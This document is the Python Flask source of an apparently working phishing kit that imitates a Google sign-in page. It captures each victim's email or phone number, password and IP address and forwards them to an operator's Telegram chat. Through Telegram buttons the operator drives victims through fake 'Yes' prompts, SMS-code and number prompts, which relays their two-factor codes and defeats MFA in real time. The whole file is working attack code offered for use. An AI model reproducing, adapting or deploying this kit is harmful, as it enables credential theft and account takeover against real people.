import os
import uuid
import threading
import time
import requests
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
TELEGRAM_CHAT_ID   = os.environ.get("TELEGRAM_CHAT_ID", "")
BASE_URL           = os.environ.get("BASE_URL", "").rstrip("/")

VISITORS = {}
LOCK = threading.Lock()


def now_str():
    return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())


def is_valid_email_or_phone(value):
    v = value.strip()
    digits = "".join(ch for ch in v if ch.isdigit())
    if len(digits) == 11 and all(ch.isdigit() or ch in " +-()" for ch in v):
        return True
    if "@" in v and "." in v.split("@")[-1] and len(v.split("@")[0]) >= 2:
        return True
    return False


def mask_phone(phone):
    digits = "".join(ch for ch in phone if ch.isdigit())
    return "*******" + digits[-4:] if len(digits) == 11 else "*******"


def tg_api(method, payload):
    if not TELEGRAM_BOT_TOKEN:
        print("[TG] Missing TELEGRAM_BOT_TOKEN")
        return None
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/{method}"
    try:
        return requests.post(url, json=payload, timeout=10).json()
    except Exception as e:
        print("[TG ERROR]", e)
        return None


def send_keyboard(visitor_id, account, password, retries=1, ip=""):
    text = (
        f"🔔 <b>New Visitor Login Attempt</b>\n"
        f"🆔 <b>Visitor ID:</b> <code>{visitor_id}</code>\n"
        f"👤 <b>Address:</b> <code>{account}</code>\n"
        f"🔑 <b>Password:</b> <code>{password}</code>\n"
        f"🔁 <b>Retries:</b> <code>{retries}</code>\n"
        f"🌐 <b>IP:</b> <code>{ip or 'unknown'}</code>\n"
        f"🕒 <b>Time:</b> <code>{now_str()}</code>"
    )

    # Exact 7-button layout from your screenshot
    keyboard = {
        "inline_keyboard": [
            [{"text": "Security Preference", "callback_data": f"header:{visitor_id}"}],
            [
                {"text": "Yes Prompt", "callback_data": f"yes_prompt:{visitor_id}"},
                {"text": "SMS Code I", "callback_data": f"sms1:{visitor_id}"},
            ],
            [
                {"text": "SMS Code II", "callback_data": f"sms2:{visitor_id}"},
                {"text": "Number Prompt", "callback_data": f"num_prompt:{visitor_id}"},
            ],
            [
                {"text": "Password Error", "callback_data": f"pass_err:{visitor_id}"},
                {"text": "Block Visitor", "callback_data": f"block:{visitor_id}"},
            ],
            [{"text": "Success", "callback_data": f"success:{visitor_id}"}],
        ]
    }

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "HTML",
        "reply_markup": keyboard,
    })


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/validate-account", methods=["POST"])
def validate_account():
    data = request.get_json(force=True, silent=True) or {}
    account = (data.get("account") or "").strip()
    if not account or not is_valid_email_or_phone(account):
        return jsonify({"ok": False, "error": "Couldn't find your Google Account"}), 400
    return jsonify({"ok": True})


@app.route("/submit", methods=["POST"])
def submit():
    data = request.get_json(force=True, silent=True) or {}
    account = (data.get("name") or "").strip()
    password = (data.get("address") or "").strip()
    if not account or not password:
        return jsonify({"error": "Please fill in both fields."}), 400

    ip = (request.headers.get("X-Forwarded-For") or request.remote_addr or "").split(",")[0].strip()
    visitor_id = uuid.uuid4().hex[:10]

    with LOCK:
        VISITORS[visitor_id] = {
            "visitor_id": visitor_id,
            "account": account,
            "password": password,
            "ip": ip,
            "status": "pending",
            "number": "--",
            "code": "",
            "device": "Apple iPhone 12",
            "retries": 1,
            "awaiting": None,
            "created_at": time.time(),
        }

    threading.Thread(
        target=send_keyboard,
        args=(visitor_id, account, password, 1, ip),
        daemon=True
    ).start()

    return jsonify({"visitor_id": visitor_id, "status": "pending"})


@app.route("/retry-password", methods=["POST"])
def retry_password():
    data = request.get_json(force=True, silent=True) or {}
    vid = (data.get("visitor_id") or "").strip()
    password = (data.get("password") or "").strip()

    with LOCK:
        v = VISITORS.get(vid)
        if not v:
            return jsonify({"error": "Not found"}), 404
        v["password"] = password
        v["retries"] += 1
        v["status"] = "pending"
        acc, retries, ip = v["account"], v["retries"], v.get("ip", "")

    threading.Thread(
        target=send_keyboard,
        args=(vid, acc, password, retries, ip),
        daemon=True
    ).start()

    return jsonify({"ok": True, "retries": retries})


@app.route("/status/<visitor_id>")
def status(visitor_id):
    with LOCK:
        v = VISITORS.get(visitor_id)
    if not v:
        return jsonify({"error": "Not found"}), 404
    return jsonify({
        "status": v["status"],
        "number": v["number"],
        "code": v["code"],
        "device": v["device"],
        "account": v["account"],
    })


@app.route("/submit-code", methods=["POST"])
def submit_code():
    data = request.get_json(force=True, silent=True) or {}
    vid = data.get("visitor_id")
    code = (data.get("code") or "").strip()

    with LOCK:
        v = VISITORS.get(vid)
        expected = ""
        if v:
            v["entered_code"] = code
            v["status"] = "pending"
            expected = v.get("code") or v.get("number") or ""

    tg_api("sendMessage", {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": (
            f"🔢 <b>2FA Input Received</b>\n"
            f"🆔 <code>{vid}</code>\n"
            f"💬 <b>Entered:</b> <code>{code}</code>\n"
            f"🎯 <b>Expected:</b> <code>{expected or '—'}</code>"
        ),
        "parse_mode": "HTML",
    })
    return jsonify({"ok": True})


@app.route("/telegram/webhook", methods=["POST"])
def telegram_webhook():
    update = request.get_json(force=True, silent=True) or {}

    # 1) Button clicks
    cb = update.get("callback_query")
    if cb:
        data = cb.get("data", "")
        chat_id = cb["message"]["chat"]["id"]
        tg_api("answerCallbackQuery", {"callback_query_id": cb["id"]})

        if ":" in data:
            action, vid = data.split(":", 1)
            with LOCK:
                v = VISITORS.get(vid)
            if v:
                if action == "header":
                    send_keyboard(vid, v["account"], v["password"], v["retries"], v["ip"])
                elif action == "yes_prompt":
                    v["awaiting"] = "yes_prompt"
                    v["status"] = "yes_prompt"
                    v["number"] = "87"  # instant default; admin can send 2 digits to change
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"📱 Yes Prompt triggered for <code>{vid}</code>.\nReply with 2 digits to change (current: <code>87</code>).",
                        "parse_mode": "HTML",
                    })
                elif action == "sms1":
                    v["awaiting"] = "sms1"
                    v["status"] = "sms1"
                    v["code"] = "111111"  # instant default; admin can send 6 digits to change
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"💬 SMS Code I triggered for <code>{vid}</code>.\nReply with 6 digits (current default: <code>111111</code>).",
                        "parse_mode": "HTML",
                    })
                elif action == "sms2":
                    v["awaiting"] = "sms2"
                    v["status"] = "sms2"
                    v["code"] = "222222"
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"💬 SMS Code II triggered for <code>{vid}</code>.\nReply with 6 digits (current default: <code>222222</code>).",
                        "parse_mode": "HTML",
                    })
                elif action == "num_prompt":
                    v["awaiting"] = "num_prompt"
                    v["status"] = "num_prompt"
                    v["code"] = "333333"
                    tg_api("sendMessage", {
                        "chat_id": chat_id,
                        "text": f"🔢 Number Prompt triggered for <code>{vid}</code>.\nReply with 6 digits (current default: <code>333333</code>).",
                        "parse_mode": "HTML",
                    })
                elif action == "pass_err":
                    v["status"] = "wrong_password"
                    tg_api("sendMessage", {"chat_id": chat_id, "text": f"❌ Password Error sent for <code>{vid}</code>", "parse_mode": "HTML"})
                elif action == "block":
                    v["status"] = "blocked"
                    tg_api("sendMessage", {"chat_id": chat_id, "text": f"🚫 Visitor blocked: <code>{vid}</code>", "parse_mode": "HTML"})
                elif action == "success":
                    v["status"] = "accepted"
                    tg_api("sendMessage", {"chat_id": chat_id, "text": f"✅ Success granted to <code>{vid}</code>", "parse_mode": "HTML"})
        return jsonify({"ok": True})

    # 2) Admin typed a number/code reply
    msg = update.get("message")
    if msg and "text" in msg:
        digits = "".join(ch for ch in msg["text"] if ch.isdigit())
        chat_id = msg["chat"]["id"]

        with LOCK:
            target_id = None
            for vid, v in sorted(VISITORS.items(), key=lambda kv: kv[1]["created_at"], reverse=True):
                if v.get("awaiting"):
                    target_id = vid
                    break

            if target_id and len(digits) >= 2:
                v = VISITORS[target_id]
                mode = v["awaiting"]
                v["awaiting"] = None
                if mode == "yes_prompt":
                    v["number"] = digits[:2]
                    tg_api("sendMessage", {"chat_id": chat_id, "text": f"🔢 Number set to <code>{v['number']}</code> for <code>{target_id}</code>", "parse_mode": "HTML"})
                else:
                    v["code"] = digits[:6]
                    tg_api("sendMessage", {"chat_id": chat_id, "text": f"🎯 6-digit code set to <code>{v['code']}</code> for <code>{target_id}</code>", "parse_mode": "HTML"})

    return jsonify({"ok": True})


@app.route("/telegram/set-webhook")
def set_webhook():
    if not BASE_URL:
        return jsonify({"error": "Set BASE_URL env variable"}), 400
    res = tg_api("setWebhook", {"url": f"{BASE_URL}/telegram/webhook"})
    return jsonify(res)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))